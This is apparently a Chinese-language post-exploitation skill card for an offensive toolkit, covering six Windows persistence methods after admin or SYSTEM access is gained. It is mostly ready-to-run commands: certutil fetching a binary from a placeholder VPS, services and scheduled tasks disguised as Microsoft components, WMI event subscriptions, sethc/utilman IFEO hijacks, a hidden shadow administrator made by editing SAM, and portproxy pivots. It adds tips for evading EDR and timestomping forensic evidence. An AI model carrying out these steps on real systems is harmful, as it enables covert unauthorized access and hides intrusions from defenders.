---
name: windows-persistence
description: >-
  要长期驻留 Windows。触发：本地管理员/SYSTEM 到手、原漏洞会被补、改密后要还在、「重启完还要能进」、
  目标上 `sc`/`schtasks` 可用且 `C:\ProgramData` 可写。产出：六路落地通道
  （服务 / schtasks / WMI 事件订阅 / IFEO / 影子账户 / portproxy），每项带权限、触发时机、检测点与逐字删除命令。
group: postexp
chain_stage: ⑪ 拿权后
absorbed:
  - windows-persistence（31 种机制的工序化收敛）
  - PERSISTENCE-WIN-KERNEL（服务层 5 / 内核层 4 / 其他 4 / 跨平台 3）
  - PERSISTENCE-WIN-LINUX（用户层 8 与 IFEO 段）
  - 影子账户 / portproxy 两个散落段
version: 1.0.0
---
# Windows 驻留六路
## 一、触发信号
- 本地 Administrators 或 SYSTEM 已到手（`whoami /groups` 有 `High Mandatory Level`），且原入口（webshell / 提权 PoC）会消失
- `sc qc` 能读、`C:\ProgramData` 可写、`sc create` 返回 `SUCCESS` → 服务路可用
- `schtasks /query /fo LIST` 正常、`\Microsoft\Windows\` 命名空间下能建任务 → 计划任务路可用
- `Get-WmiObject -Namespace root\subscription -Class __EventFilter` 能查 → WMI 路可用（SYSTEM 才稳）
- `reg add "HKLM\SOFTWARE\...\Image File Execution Options"` 成功 → IFEO 路可用；需要「登录界面不用口令也进」的活体后门也走它
- 需要「从外网打到内网某个端口」→ portproxy 路；`net user` 列表会被审计 → 影子账户路
- 返回码参考：`sc start` 退出码 `1053`（服务超时）、`schtasks` 报 `ERROR: Access is denied.`、`netsh` 报 `The service cannot be started`
## 二、判据
| 级别 | 判定条件（门槛写死） | 记什么 |
|---|---|---|
| `confirmed` | 断掉原入口（换新 RDP/WinRM 会话、重启目标服务、等过一次任务触发）后仍拿到执行，且触发链完整：`sc qc` 显示 `START_TYPE : AUTO_START` / `schtasks /query /v` 的 `Last Run Time` 有值且非 `N/A` / `Get-WmiObject __FilterToConsumerBinding` 三件套齐 | 路径 + 二进制路径 + 触发时机 + 验证命令 + 回显 |
| `unverified` | 注册表/任务/服务写进去了，但**一次触发都没等到**（`start= demand` 没 start、任务下次运行时间在未来、WMI 订阅没绑 binding） | 只进台账 |
| `hint` | 只有键值没有二进制（`ImagePath` 指的文件不存在）；只有 `net user` 里一个新名字还没尝试登录 | 记线索 |
| `false-positive` | `sc create` 成功但 `sc start` 报 `1053`（exe 不是真服务，SCM 超时，重启也不会起）；`schtasks /ru SYSTEM` 缺 `/rl HIGHEST` 或账户无「作为批处理作业登录」权限；WMI 只建 Filter+Consumer 漏了 `__FilterToConsumerBinding`；影子账户只删 `Names` 项没保 RID 键（登录报「用户名或密码不正确」）；`iphlpsvc` 为 Disabled（加固基线常见）导致 portproxy 命令成功但不转发；IFEO 写 `cmd.exe` 被 EDR 定点规则秒删 | 记排除原因 |
硬门槛：**必须有一次「与被植入通道无关」的新会话或新触发**。同一个 webshell 里 `sc start` 成功不算。
## 三、命令
### 3.1 服务（覆盖 boot 阶段，早于用户登录；隐蔽度 ★★☆☆☆；暴露面 7045/4697 + Sysmon 12/13）
```bat
:: 二进制先从 <VPS> 拉下来（先按 av-edr-evasion 过 oracle）
certutil -urlcache -split -f http://<VPS>/wdh.exe "C:\ProgramData\Microsoft\DriverStore\wdh.exe"
:: 注意 = 后必须有空格，缺空格会报 "The specified service does not exist"
sc create WinSvcHost binPath= "C:\ProgramData\Microsoft\DriverStore\wdh.exe" type= own start= delayed-auto error= normal DisplayName= "Windows Driver Host" obj= "LocalSystem" password= ""
sc description WinSvcHost "Provides driver deployment and device metadata refresh for Windows."
sc failure WinSvcHost reset= 86400 actions= restart/60000/restart/120000/restart/300000
sc start WinSvcHost & sc qc WinSvcHost
:: 删除
sc stop WinSvcHost & sc delete WinSvcHost
reg delete "HKLM\SYSTEM\CurrentControlSet\Services\WinSvcHost" /f
del /f /q "C:\ProgramData\Microsoft\DriverStore\wdh.exe"
```
先 `start= demand` 验证 `sc start` 不报 1053，再改 `start= auto`；直接 auto 会让 SCM 进入自愈循环，事件日志 7000/7001 刷屏等于自曝。
### 3.2 schtasks（覆盖 登录/定时；隐蔽度 ★★☆☆☆；藏在 `\Microsoft\Windows\` 命名空间下与系统任务同前缀）
```bat
schtasks /create /tn "\Microsoft\Windows\UpdateOrchestrator\CacheTask" /tr "C:\ProgramData\Microsoft\Caches\ct.exe" /sc minute /mo 20 /ru SYSTEM /rl HIGHEST /f
schtasks /query /tn "\Microsoft\Windows\UpdateOrchestrator\CacheTask" /fo LIST /v | findstr /i "Last Run Time Last Result Status"
schtasks /run /tn "\Microsoft\Windows\UpdateOrchestrator\CacheTask"
:: 删除
schtasks /delete /tn "\Microsoft\Windows\UpdateOrchestrator\CacheTask" /f
del /f /q "C:\ProgramData\Microsoft\Caches\ct.exe"
```
### 3.3 WMI 事件订阅（覆盖 无文件、不占启动项；隐蔽度 ★★★★☆；暴露面 `root\subscription` 三件套）
```powershell
$F = Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments @{
  Name='WinPhoneSvc'; EventNameSpace='root\cimv2'; QueryLanguage='WQL'
  Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"}
$C = Set-WmiInstance -Namespace root\subscription -Class CommandLineEventConsumer -Arguments @{
  Name='WinPhoneSvcC'; CommandLineTemplate='C:\ProgramData\Microsoft\Caches\ct.exe'
  ExecutablePath='C:\ProgramData\Microsoft\Caches\ct.exe'}
Set-WmiInstance -Namespace root\subscription -Class __FilterToConsumerBinding -Arguments @{Filter=$F; Consumer=$C}
# 验证三件套必须都在（少一件就是永不触发）
Get-WmiObject -Namespace root\subscription -Class __EventFilter -Filter "Name='WinPhoneSvc'" | ft Name,Query
Get-WmiObject -Namespace root\subscription -Class CommandLineEventConsumer -Filter "Name='WinPhoneSvcC'" | ft Name,ExecutablePath
Get-WmiObject -Namespace root\subscription -Class __FilterToConsumerBinding | ft Filter,Consumer
# 删除（顺序：先断 binding，再删两个对象）
Get-WmiObject -Namespace root\subscription -Class __FilterToConsumerBinding -Filter "__Path LIKE '%WinPhoneSvc%'" | Remove-WmiObject
Get-WmiObject -Namespace root\subscription -Class CommandLineEventConsumer -Filter "Name='WinPhoneSvcC'" | Remove-WmiObject
Get-WmiObject -Namespace root\subscription -Class __EventFilter -Filter "Name='WinPhoneSvc'" | Remove-WmiObject
```
### 3.4 IFEO 调试器劫持（覆盖 登录界面热键，SYSTEM 权限；隐蔽度 ★★★☆☆；零常驻、不占启动时间）
```bat
:: 指向自己的 exe，别用 cmd.exe（cmd.exe 是几乎所有 EDR 的定点规则）
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d "C:\ProgramData\Microsoft\Caches\ct.exe" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\utilman.exe" /v Debugger /t REG_SZ /d "C:\ProgramData\Microsoft\Caches\ct.exe" /f
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger
:: 删除
for %e in (sethc.exe utilman.exe osk.exe Magnify.exe Narrator.exe AtBroker.exe DisplaySwitch.exe) do @reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\%e" /v Debugger /f
```
```powershell
'sethc.exe','utilman.exe','osk.exe','Magnify.exe','Narrator.exe','AtBroker.exe','DisplaySwitch.exe' |
  ForEach-Object { reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\$_" /v Debugger /f 2>$null }
```
触发方式是「按需」：登录界面连按 5 次 Shift（sethc）/ Win+U（utilman），系统以 SYSTEM 拉起目标程序后被 `Debugger` 重定向。
### 3.5 影子账户（覆盖 留一个管理员但 `net user` 看不见；隐蔽度 ★★★☆☆）
```bat
net user support$ P@ssw0rd!2026 /add /comment:"Support Account" /expires:never
net localgroup administrators support$ /add
:: ① 临时给 Administrators 放开 SAM 读权限（当前必须是 SYSTEM/管理员）
powershell -c "$k=[Microsoft.Win32.Registry]::LocalMachine.OpenSubKey('SAM\SAM',[Microsoft.Win32.RegistryKeyPermissionCheck]::ReadWriteSubTree,[System.Security.AccessControl.RegistryRights]::ChangePermissions);$a=$k.GetAccessControl();$a.SetAccessRule((New-Object System.Security.AccessControl.RegistryAccessRule([System.Security.Principal.SecurityIdentifier]'S-1-5-32-544','FullControl','ContainerInherit','None','Allow')));$k.SetAccessControl($a)"
:: ② 取 RID：(Default) 那行 REG_BINARY 的末 4 字节就是 RID（如 3f5 → 000003F5）
reg query "HKLM\SAM\SAM\Domains\Account\Users\Names\support$"
:: ③ 先备份 Names 项再删（net user 枚举走 Names；RID 键保留，账号仍可用）
reg export "HKLM\SAM\SAM\Domains\Account\Users\Names\support$" C:\Users\Public\n.reg /y
reg delete "HKLM\SAM\SAM\Domains\Account\Users\Names\support$" /f
net user                                              :: 列表里已看不到 support$
:: ④ 还原 SAM 权限（改了不还原，权限异常本身就是痕迹）
powershell -c "$k=[Microsoft.Win32.Registry]::LocalMachine.OpenSubKey('SAM\SAM',[Microsoft.Win32.RegistryKeyPermissionCheck]::ReadWriteSubTree,[System.Security.AccessControl.RegistryRights]::ChangePermissions);$a=$k.GetAccessControl();$a.RemoveAccessRuleSpecific((New-Object System.Security.AccessControl.RegistryAccessRule([System.Security.Principal.SecurityIdentifier]'S-1-5-32-544','FullControl','ContainerInherit','None','Allow')));$k.SetAccessControl($a)"
:: 验证（不改别人的口令）
runas /user:support$ cmd
:: 删除：两步，顺序固定（先 Users\RID，再 Names）
reg delete "HKLM\SAM\SAM\Domains\Account\Users\000003F5" /f
reg delete "HKLM\SAM\SAM\Domains\Account\Users\Names\support$" /f
net localgroup administrators
```
**动 SAM 的代价**：乱删 `SAM\SAM` 树会锁死 SAM，RID 键删错会连带别的账号。动之前先 `reg export "HKLM\SAM\SAM" C:\Users\Public\sam-full.reg /y` 或建还原点。
### 3.6 portproxy（覆盖 把内网端口外引/把入口换个端口；隐蔽度 ★★★★☆；重建简单）
```bat
:: 依赖 iphlpsvc（加固基线常被设为 Disabled）
sc qc iphlpsvc | findstr /i STATE & net start iphlpsvc 2>nul
netsh interface portproxy add v4tov4 listenport=8081 listenaddress=0.0.0.0 connectport=445 connectaddress=10.0.0.5
netsh advfirewall firewall add rule name="IIS Cache Sync" dir=in action=allow protocol=TCP localport=8081
netsh interface portproxy show all
:: 验证：从攻击机 curl -m 5 -sI http://<TARGET>:8081/ ; nc -z -w2 <TARGET> 8081
:: 删除
netsh interface portproxy delete v4tov4 listenport=8081 listenaddress=0.0.0.0
netsh advfirewall firewall delete rule name="IIS Cache Sync"
netsh interface portproxy show all & netsh advfirewall firewall show rule name="IIS Cache Sync"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\PortProxy\v4tov4\tcp"   :: 复核残留
```
## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 服务路稳定，要更隐蔽 | 换 svchost 寄生（`ServiceDll` + 私有分组） | 本卡 3.1 的 svchost 形态 |
| SYSTEM 到手 | lsass / SAM / NTDS | `host-credential-harvest` |
| 内网有未授权端口 | portproxy 外引 + 隧道 | `tunnel-c2` |
| 有域管理权限 | GPO / SYSVOL 派发 | `ad-domain-dominance` |
| 落地 exe 被查杀 | 换无文件加载 | `av-edr-evasion` |
| 只需要进程内驻留 | 服务端内存马 | `memory-shell-implant` |
| 要撤干净 | 逐条删除 + 复核 | `anti-forensics` → `cleanup-verify` |
| 目标是终端而非服务器 | 终端面（LAPS / 客户端管理） | `score-coverage` 的终端段 |
## 五、常见假阴性
1. **`sc create` 成功就当成了**：`sc start` 报 `1053` 说明 exe 没实现 `SetServiceStatus`，SCM 会直接放弃，重启也不起。必须看 `sc qc` 的 `START_TYPE` 与 `sc query` 的 `STATE`。
2. **`schtasks /ru SYSTEM` 缺 `/rl HIGHEST` 或账户无「作为批处理作业登录」权限**：任务状态 `Ready` 但 `Last Run Time` 永远 `N/A`——这才是判断依据，不是「创建成功」。
3. **WMI 三件套漏一件**：只建 `__EventFilter` + `CommandLineEventConsumer`、没建 `__FilterToConsumerBinding`，永不触发；反过来只删 binding 不删对象，`__EventFilter` 一直留着。
4. **影子账户只删 `Names` 项**：账号名从 `net user` 消失，但 `Users\<RID>` 还在——登录报「用户名或密码不正确」，你看不见它，取证方一查 SAM 就是一条钉死的后门。
5. **portproxy 写了但 `iphlpsvc` 被 Disabled**：三条 `netsh` 全返回成功，转发完全不工作。先 `sc qc iphlpsvc`。
6. **IFEO 指向 `cmd.exe`**：几乎被所有 EDR 定点拦截并告警；换自定义 exe 名，或改用 `...\SilentProcessExit\<exe>` 子键（`MonitorProcess` + `ReportingMode`）。
7. **`start= auto` 但服务依赖缺失**（依赖 `Tcpip`/`RpcSs` 而目标改过名）：事件日志 7000/7001，重启后自动放弃启动。
8. **32 位 shell 写 64 位注册表视图**：`reg add` 在 32 位 cmd 里落到 `WOW6432Node`，64 位 explorer 读不到。
## 六、清理与留痕
- 六路都给了删除命令；删完必须复核：`sc qc` 无、`schtasks /query` 无、`Get-WmiObject __FilterToConsumerBinding` 无、`reg query ... IFEO` 无 `Debugger`、`net user` 无、`netsh interface portproxy show all` 空。
- 事件日志是留痕主体（7045 服务创建 / 4697 / 4688 命令行 / Sysmon 12-13 注册表写 / Sysmon 7 非系统目录 DLL 加载 / Security 4720 账号创建），处理归 `anti-forensics`。
- 落地文件放与目标既有软件同风格的路径（`C:\ProgramData\Microsoft\...`），删除时按原路径 `del /f /q` 并清掉空目录。
- SAM 的 ACL 改过必须还原，否则 `reg query HKLM\SAM\SAM` 权限异常就是一条独立痕迹。
- 时间戳：`(Get-Item $f).LastWriteTime=...` 只改 `$STANDARD_INFORMATION`(0x10)，`$FILE_NAME`(0x30) 仍是当天，要 `setMACE`/`SetMFT` 一起改，否则 `MFTECmd` 一对就露。
- 报告只写「路径 + 触发时机 + 验证命令 + 验证回显」，不写口令与哈希正文。
## 七、与相邻卡分工
本卡只管 Windows 单机落地型驻留的六条主路（服务 / schtasks / WMI / IFEO / 影子账户 / portproxy）；服务端进程内无文件驻留归 `memory-shell-implant`，落地被查杀归 `av-edr-evasion`，域级驻留归 `ad-domain-dominance`，抹痕迹归 `anti-forensics`。
